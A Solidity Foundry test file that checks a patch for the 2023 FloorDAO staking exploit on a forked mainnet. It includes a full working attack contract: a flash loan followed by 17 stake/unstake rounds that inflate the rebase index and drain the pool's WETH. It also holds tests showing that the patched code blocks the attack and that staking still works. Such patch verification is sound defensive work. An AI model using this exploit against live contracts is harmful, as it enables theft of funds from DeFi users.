// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the FloorDAO (Sep 2023) staking exploit.
//
// The fix (patch/fix.diff): FloorStaking.stake() calls rebase() BEFORE it pulls the
// staker's FLOOR, instead of after. rebase() books FLOOR.balanceOf(staking) - circulatingSupply
// as next epoch's reward; measured before the deposit arrives, the deposit is no longer
// counted as reward. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/contracts/Staking.sol) compiled with the on-chain contract's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-09-FloorDAO_exp --match-path test/FloorDAO_patch.sol -vv

interface IFloorStakingP {
    function unstake(address _to, uint256 _amount, bool _trigger, bool _rebasing) external returns (uint256);
    function stake(address _to, uint256 _amount, bool _rebasing, bool _claim) external returns (uint256);
    function rebase() external returns (uint256);
    function epoch() external view returns (uint256 length, uint256 number, uint256 end, uint256 distribute);
}

interface IsFloorP is IERC20 {
    function circulatingSupply() external view returns (uint256);
    function index() external view returns (uint256);
}

IERC20 constant FLOOR = IERC20(0xf59257E961883636290411c11ec5Ae622d19455e);
IsFloorP constant SFLOOR = IsFloorP(0x164AFe96912099543BC2c48bb9358a095Db8e784);
IERC20 constant GFLOOR = IERC20(0xb1Cc59Fc717b8D4783D41F952725177298B5619d);
IERC20 constant WETH_TOKEN = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IFloorStakingP constant STAKING = IFloorStakingP(0x759c6De5bcA9ADE8A1a2719a31553c4B7DE02539);
Uni_Pair_V3 constant POOL = Uni_Pair_V3(0xB386c1d831eED803F5e8F274A59C91c4C22EEAc0);

/// The DeFiHackLabs attack from test/FloorDAO_exp.sol, moved into its own contract so it
/// can run against both versions (same flash loan, same 17 stake/unstake rounds, same swap).
contract FloorAttacker {
    uint256 flashAmount;

    function run() external {
        flashAmount = FLOOR.balanceOf(address(POOL)) - 1;
        POOL.flash(address(this), 0, flashAmount, "");
        uint256 profitAmount = FLOOR.balanceOf(address(this));
        POOL.swap(address(this), false, int256(profitAmount), uint160(0xfFfd8963EFd1fC6A506488495d951d5263988d25), "");
    }

    function uniswapV3FlashCallback(uint256, /*fee0*/ uint256 fee1, bytes calldata) external {
        uint256 i = 0;
        while (i < 17) {
            uint256 balanceAttacker = FLOOR.balanceOf(address(this));
            uint256 balanceStaking = FLOOR.balanceOf(address(STAKING));
            uint256 circulatingSupply = SFLOOR.circulatingSupply();
            if (balanceAttacker + balanceStaking > circulatingSupply) {
                FLOOR.approve(address(STAKING), balanceAttacker);
                STAKING.stake(address(this), balanceAttacker, false, true);
                uint256 gFloorBalance = GFLOOR.balanceOf(address(this));
                STAKING.unstake(address(this), gFloorBalance, true, false);
                i += 1;
            }
        }
        FLOOR.transfer(msg.sender, flashAmount + fee1);
    }

    function uniswapV3SwapCallback(int256, int256 amount1Delta, bytes calldata) external {
        int256 amount = amount1Delta;
        if (amount <= 0) amount = 0 - amount;
        FLOOR.transfer(msg.sender, uint256(amount));
    }
}

contract FloorDAOPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x759c6de5bca9ade8a1a2719a31553c4b7de02539.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_068_772);
        vm.label(address(FLOOR), "FLOOR");
        vm.label(address(SFLOOR), "sFLOOR");
        vm.label(address(GFLOOR), "gFLOOR");
        vm.label(address(STAKING), "FloorStaking");
        vm.label(address(POOL), "Pool");
    }

    function _applyPatch() internal {
        vm.etch(address(STAKING), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched staking contract over-pays and the pool's WETH is drained.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolWethBefore = WETH_TOKEN.balanceOf(address(POOL));
        uint256 indexBefore = SFLOOR.index();
        FloorAttacker attacker = new FloorAttacker();
        attacker.run();
        uint256 profit = WETH_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: index before", indexBefore, 9);
        emit log_named_decimal_uint("vulnerable: index after", SFLOOR.index(), 9);
        emit log_named_decimal_uint("vulnerable: attacker WETH", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH lost", poolWethBefore - WETH_TOKEN.balanceOf(address(POOL)), 18);
        assertGt(profit, 40 ether, "vulnerable staking should be drained");
        assertGt(SFLOOR.index(), indexBefore, "index inflated");
    }

    /// The patched contract: the same attack cannot repay its flash loan and reverts;
    /// the pool keeps its WETH, the staking contract its FLOOR, and the index does not move.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolWethBefore = WETH_TOKEN.balanceOf(address(POOL));
        uint256 poolFloorBefore = FLOOR.balanceOf(address(POOL));
        uint256 stakingFloorBefore = FLOOR.balanceOf(address(STAKING));
        uint256 indexBefore = SFLOOR.index();

        FloorAttacker attacker = new FloorAttacker();
        vm.expectRevert("ERC20: transfer amount exceeds balance");
        attacker.run();

        emit log_named_decimal_uint("patched: pool WETH", WETH_TOKEN.balanceOf(address(POOL)), 18);
        emit log_named_decimal_uint("patched: staking FLOOR", FLOOR.balanceOf(address(STAKING)), 9);
        assertEq(WETH_TOKEN.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(WETH_TOKEN.balanceOf(address(POOL)), poolWethBefore, "pool keeps its WETH");
        assertEq(FLOOR.balanceOf(address(POOL)), poolFloorBefore, "pool keeps its FLOOR");
        assertEq(FLOOR.balanceOf(address(STAKING)), stakingFloorBefore, "staking keeps its FLOOR");
        assertEq(SFLOOR.index(), indexBefore, "index unchanged");
    }

    /// The attack's core step in isolation, without the flash loan: one stake/unstake round
    /// trip through the triggered rebase returns at most the deposit on the patched code.
    function test_patched_roundTripNoLongerInflatesIndex() public {
        _applyPatch();
        address whale = makeAddr("whale");
        uint256 amount = 152_089e9;
        deal(address(FLOOR), whale, amount);
        uint256 indexBefore = SFLOOR.index();

        vm.startPrank(whale);
        FLOOR.approve(address(STAKING), amount);
        STAKING.stake(whale, amount, false, true);
        (,,, uint256 distribute) = STAKING.epoch();
        assertEq(distribute, 0, "deposit not booked as reward");
        STAKING.unstake(whale, GFLOOR.balanceOf(whale), true, false);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: FLOOR in", amount, 9);
        emit log_named_decimal_uint("patched: FLOOR out", FLOOR.balanceOf(whale), 9);
        assertEq(SFLOOR.index(), indexBefore, "index unchanged");
        assertLe(FLOOR.balanceOf(whale), amount, "no more FLOOR out than in");
        assertGe(FLOOR.balanceOf(whale) + 1, amount, "the deposit comes back (rounding only)");
    }

    /// The patch keeps staking working: honest stake/unstake in both receipt forms, and
    /// genuine yield (FLOOR the contract holds beyond the staked supply) is still distributed.
    function test_patched_stakingAndYieldStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(FLOOR), alice, 200e9);

        vm.startPrank(alice);
        FLOOR.approve(address(STAKING), 200e9);
        assertEq(STAKING.stake(alice, 100e9, true, true), 100e9, "sFLOOR leg");
        assertEq(SFLOOR.balanceOf(alice), 100e9, "1 sFLOOR per FLOOR");
        STAKING.stake(alice, 100e9, false, true);
        uint256 g = GFLOOR.balanceOf(alice);
        assertGt(g, 0, "gFLOOR minted");

        SFLOOR.approve(address(STAKING), 100e9);
        assertEq(STAKING.unstake(alice, 100e9, false, true), 100e9, "sFLOOR redeems 1:1");
        uint256 out = STAKING.unstake(alice, g, false, false);
        assertGe(out + 1, 100e9, "gFLOOR redeems the deposit (rounding only)");
        assertLe(out, 100e9);
        vm.stopPrank();

        // Genuine yield: the contract holds 50,000 FLOOR more than its staked supply needs.
        uint256 staked = SFLOOR.circulatingSupply();
        deal(address(FLOOR), address(STAKING), staked + 50_000e9);
        uint256 indexBefore = SFLOOR.index();
        STAKING.rebase(); // books the surplus as next epoch's reward (epoch backlog: the epoch is over)
        (,,, uint256 distribute) = STAKING.epoch();
        assertGe(distribute, 50_000e9, "surplus booked");
        STAKING.rebase(); // distributes it
        emit log_named_decimal_uint("patched: index before yield", indexBefore, 9);
        emit log_named_decimal_uint("patched: index after yield", SFLOOR.index(), 9);
        assertGt(SFLOOR.index(), indexBefore, "real yield still raises the index");
    }
}
